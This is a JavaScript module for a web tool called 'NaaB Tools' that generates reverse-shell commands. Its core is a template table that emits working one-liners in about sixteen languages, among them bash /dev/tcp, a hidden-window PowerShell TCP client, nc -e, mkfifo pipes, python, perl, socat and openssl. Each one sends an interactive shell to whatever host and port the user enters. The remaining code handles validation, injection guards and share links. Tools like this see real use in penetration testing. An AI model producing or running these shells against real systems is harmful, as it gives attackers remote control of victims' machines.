/**
 * NaaB Tools — Reverse Shell Generator Tool Module
 */
import { $, toast, copyText, focusResult, isIPv4, isIPv6, isDomain } from '../core/utils.js';
import { readHashParams, writeHashParams, clearHashParams, copyShareLink } from '../core/deeplink.js';

// Private/reserved listener targets stay out of automatic URL/hash history
// (same rule as ipdns.js) — explicit Copy Link may still share them.
function isPrivateRevTarget(v) {
  let s = String(v == null ? '' : v).trim();
  if (!s) return false;
  // Strip RFC 4007 zone id ("%eth0") before checks.
  const pct = s.indexOf('%');
  if (pct >= 0) s = s.slice(0, pct);
  if (!s) return false;
  if (isIPv4(s)) {
    return (
      s.startsWith('10.') || s.startsWith('192.168.') || s.startsWith('127.') ||
      s.startsWith('169.254.') || /^172\.(1[6-9]|2\d|3[01])\./.test(s) || s === '0.0.0.0' ||
      s === '255.255.255.255' || /^24[0-9]\./.test(s) || /^25[0-5]\./.test(s) ||
      /^100\.(6[4-9]|[78]\d|9\d|1[01]\d|12[0-7])\./.test(s) ||
      s.startsWith('192.0.2.') || s.startsWith('198.51.100.') || s.startsWith('203.0.113.') ||
      /^198\.(1[89])\./.test(s) ||
      s.startsWith('192.0.0.') || s.startsWith('192.88.99.') || s.startsWith('0.')
    );
  }
  if (isIPv6(s)) {
    const low = s.toLowerCase();
    if (low === '::1' || low === '::' || low === '0:0:0:0:0:0:0:1' || low === '0::1') return true;
    const h0 = parseInt((low.split(':')[0] || ''), 16);
    if (Number.isFinite(h0) && h0 >= 0xfc00 && h0 <= 0xfdff) return true;
    const firstHextet = low.split(':')[0] || '';
    if (/^fe[89ab][0-9a-f]{0,2}$/i.test(firstHextet)) return true;
    if (low.startsWith('2001:db8:') || low.startsWith('2001:0db8:')) return true;
    // Hex-form IPv4-mapped tails (::ffff:c0a8:101 etc.)
    if (low.startsWith('::ffff:')) {
      const hexTail = low.match(/:([0-9a-f]{1,4}):([0-9a-f]{1,4})$/);
      if (hexTail) {
        const n = ((parseInt(hexTail[1], 16) << 16) | parseInt(hexTail[2], 16)) >>> 0;
        const b0 = (n >>> 24) & 255, b1 = (n >>> 16) & 255, b2 = (n >>> 8) & 255, b3 = n & 255;
        if (isPrivateRevTarget(`${b0}.${b1}.${b2}.${b3}`)) return true;
      }
    }
    // IPv4-mapped/compatible tails (::ffff:10.x, ::10.0.0.1, ...)
    const tail = low.match(/(\d+\.\d+\.\d+\.\d+)$/);
    if (tail && isIPv4(tail[1]) && isPrivateRevTarget(tail[1])) return true;
    return false;
  }
  const low = s.toLowerCase().replace(/\.+$/, '');
  if (low === 'localhost' || low === 'home.arpa' || low === 'invalid') return true;
  return low === 'localhost' || low === 'home.arpa' ||
    low.endsWith('.localhost') || low.endsWith('.local') ||
    low.endsWith('.internal') || low.endsWith('.lan') ||
    low.endsWith('.home.arpa') || low.endsWith('.invalid');
}

export function initRevshellTool() {
  const rsGenBtn = $('rsGen');
  if (!rsGenBtn) return;

  // True only for the deep-link auto-run on page load, so loading a shared
  // link never steals focus (explicit clicks always move focus as before).
  let suppressFocusOnce = false;

  const isIpv6Target = (ip) => isIPv6(ip);

  const ipv6Note = (ip) => isIpv6Target(ip)
    ? '# NOTE: /dev/tcp and classic one-liners are often IPv4-only — prefer python/socat (IPv6-ready) for this target.\n'
    : '';
  // Defense-in-depth: validators already forbid whitespace/quotes/metachars, but
  // assert again at generation time so a future validator relaxation cannot turn
  // into shell-string injection (all templates interpolate ip/port unescaped).
  const assertSafeShellArgs = (ip, port) => {
    if (!/^[A-Za-z0-9.:_%-]+$/.test(ip) || !/^\d+$/.test(port)) throw new Error('Unsafe target/port');
  };
  const rsTemplates = {
    bash: (ip, p) => `${ipv6Note(ip)}bash -i >& /dev/tcp/${ip}/${p} 0>&1`,
    python: (ip, p) => `python3 -c 'import socket,subprocess,os;af=socket.AF_INET6 if ":" in "${ip}" else socket.AF_INET;s=socket.socket(af,socket.SOCK_STREAM);s.connect(("${ip}",${p},0,0) if af==socket.AF_INET6 else ("${ip}",${p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    php: (ip, p) => `php -r '$sock=fsockopen("${ip}",${p});$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);'`,
    powershell: (ip, p) => `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${p});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
    netcat: (ip, p) => isIpv6Target(ip) ? `nc -6 -e /bin/sh ${ip} ${p}\n# Alt (no -e): rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -6 ${ip} ${p} >/tmp/f` : `nc -e /bin/sh ${ip} ${p}\n# Alt (no -e): rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${p} >/tmp/f`,
    ruby: (ip, p) => `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("${ip}","${p}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read} end'`,
    perl: (ip, p) => isIpv6Target(ip)
      ? `# NOTE: classic perl PF_INET payload below is IPv4-only — use socat/nc -6 or python for IPv6:\n# perl -e 'use Socket;...' (IPv4 only, target was IPv6 ${ip})`
      : `perl -e 'use Socket;$i="${ip}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    nodejs: (ip, p) => `${ipv6Note(ip)}node -e 'require("child_process").exec("bash -i >& /dev/tcp/${ip}/${p} 0>&1")'`,
    java: (ip, p) => `# Save as R.java, then: javac R.java && java R\nimport java.io.*;import java.net.*;public class R{public static void main(String[] a)throws Exception{Socket s=new Socket("${ip}",${p});Process p=Runtime.getRuntime().exec("/bin/sh -i");new Thread(()->{try{InputStream is=s.getInputStream();OutputStream os=p.getOutputStream();int c;while((c=is.read())>=0)os.write(c);os.flush();}catch(Exception e){}}).start();InputStream pi=p.getInputStream();OutputStream os=s.getOutputStream();int c;while((c=pi.read())>=0)os.write(c);os.flush();}}`,
    lua: (ip, p) => `lua -e 'require("socket");require("os");local s=socket.tcp();s:connect("${ip}",${p});local t={client=s};local f=(loadstring or load)("local t=...;while true do local x=t.client:receive();if x==nil then break end;local p=io.popen(x);local o=p:read("*a");t.client:send(o);end");f(t)'`,
    socat: (ip, p) => `socat ${isIpv6Target(ip) ? `TCP6:[${ip}]:${p}` : `TCP:${ip}:${p}`} EXEC:'bash -li',pty,stderr,setsid,sigint,sane`,
    busybox: (ip, p) => isIpv6Target(ip) ? `busybox nc -6 ${ip} ${p} -e /bin/sh` : `busybox nc ${ip} ${p} -e /bin/sh`,
    openssl: (ip, p) => `# On attacker: openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes\n#   openssl s_server -quiet -key key.pem -cert cert.pem -port ${p}\n# On target:\nopenssl s_client -quiet -connect ${isIpv6Target(ip) ? `[${ip}]:${p}` : `${ip}:${p}`} | /bin/bash 2>&1 | openssl s_client -quiet -connect ${isIpv6Target(ip) ? `[${ip}]:${p}` : `${ip}:${p}`}`,
    golang: (ip, p) => `echo 'package main;import("os/exec";"net");func main(){c,_:=net.Dial("tcp","${isIpv6Target(ip) ? `[${ip}]:${p}` : `${ip}:${p}`}");cmd:=exec.Command("/bin/sh","-i");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/r.go && go run /tmp/r.go`,
    zsh: (ip, p) => `zsh -c 'zmodload zsh/net/tcp;ztcp ${ip} ${p};exec 0<&$REPLY 1>&$REPLY 2>&$REPLY;/bin/sh -i'`,
    mkfifo: (ip, p) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${isIpv6Target(ip) ? `-6 ${ip}` : `${ip}`} ${p} >/tmp/f`,
  };

  function isValidTarget(v) {
    if (!v || /\s/.test(v)) return false;
    return isIPv4(v) || isIPv6(v) || isDomain(v);
  }

  function validPort(v) {
    const n = parseInt(v, 10);
    return Number.isFinite(n) && n > 0 && n <= 65535 && String(n) === v;
  }

  rsGenBtn.addEventListener('click', () => {
    const quiet = suppressFocusOnce;
    suppressFocusOnce = false;
    const langEl = $('rsLang');
    const ipEl = $('rsIp');
    const portEl = $('rsPort');
    const out = $('rsOutput');
    if (!langEl || !ipEl || !portEl || !out) return;
    const lang = langEl.value;
    const ipRaw = ipEl.value.trim();
    const portRaw = portEl.value.trim();
    const fail = (msg, focusEl) => {
      out.textContent = msg;
      // Keep the message visible but marked non-copyable (see rsCopy guard below)
      out.classList.add('empty');
      if (focusEl && !quiet) focusEl.focus();
    };
    if (!ipRaw) {
      fail('Error: Enter a target IP or hostname (e.g. 10.0.0.1).', $('rsIp'));
      return;
    }
    if (!portRaw) {
      fail('Error: Enter a port 1-65535 (e.g. 4444).', $('rsPort'));
      return;
    }
    const ip = ipRaw;
    const port = portRaw;
    if (!isValidTarget(ip)) {
      fail('Error: Invalid target. Use a valid IPv4 (10.0.0.1), IPv6 (::1), or hostname (attacker.example.com).');
      return;
    }
    if (!validPort(port)) {
      fail('Error: Invalid port. Must be 1-65535.');
      return;
    }
    const tpl = Object.prototype.hasOwnProperty.call(rsTemplates, lang) ? rsTemplates[lang] : undefined;
    if (typeof tpl !== 'function') {
      fail('Error: Unknown language selected.');
      return;
    }
    try { assertSafeShellArgs(ip, port); } catch {
      fail('Error: Invalid characters in target or port.');
      return;
    }
    out.textContent = tpl(ip, port);
    out.classList.remove('empty');
    // NOTE: no automatic URL sync — shared links are explicit via Copy Link.
    // Private/lab targets are never kept in the URL (Copy Link also blocks them).
    if (isPrivateRevTarget(ip)) clearHashParams();
    if (!quiet) focusResult(out);
  });

  if ($('rsCopy')) {
    $('rsCopy').addEventListener('click', async () => {
      const out = $('rsOutput');
      const v = out.textContent;
      // Never copy placeholders or error text — both carry the 'empty' marker,
      // and the prefix check guards text injected before this fix or by hand
      if (!v || out.classList.contains('empty') || /^Error:/.test(v.trim())) {
        toast('Nothing to copy — generate a valid command first');
        return;
      }
      const ok = await copyText(v);
      toast(ok ? 'Copied!' : 'Copy failed');
    });
  }

  if ($('rsLink')) {
    $('rsLink').addEventListener('click', async () => {
      const ipEl = $('rsIp');
      const portEl = $('rsPort');
      const langEl = $('rsLang');
      if (!ipEl || !portEl || !langEl) return;
      const ip = ipEl.value.trim();
      const port = portEl.value.trim();
      if (!ip || !port) { toast('Enter target and port first'); return; }
      if (!isValidTarget(ip)) { toast('Invalid target — fix it before sharing'); return; }
      if (!validPort(port)) { toast('Invalid port — must be 1-65535'); return; }
      // Private/lab targets never enter share links (same rule as ipdns).
      if (isPrivateRevTarget(ip)) {
        clearHashParams();
        toast('Private targets are never included in share links');
        await copyShareLink();
        return;
      }
      writeHashParams({ lang: langEl.value, ip, port });
      await copyShareLink();
    });
  }

  // NOTE: intentionally no auto-generate on load — output appears only
  // after the user picks a language/target and clicks Generate,
  // except when opened via a shared deep link (#lang=..&ip=..&port=..).

  // Deep-link restore
  try {
    const hp = readHashParams();
    let touched = false;
    if (typeof hp.lang === 'string' && Object.prototype.hasOwnProperty.call(rsTemplates, hp.lang)) {
      $('rsLang').value = hp.lang;
      $('rsLang').dispatchEvent(new Event('change', { bubbles: true }));
      touched = true;
    }
    if (typeof hp.ip === 'string' && hp.ip.length > 0 && hp.ip.length <= 253) {
      $('rsIp').value = hp.ip;
      touched = true;
    }
    if (typeof hp.port === 'string' && /^\d{1,5}$/.test(hp.port)) {
      $('rsPort').value = hp.port;
      touched = true;
    }
    if (touched) { suppressFocusOnce = true; rsGenBtn.click(); }
  } catch {
    // Ignore malformed deep links
  }
}
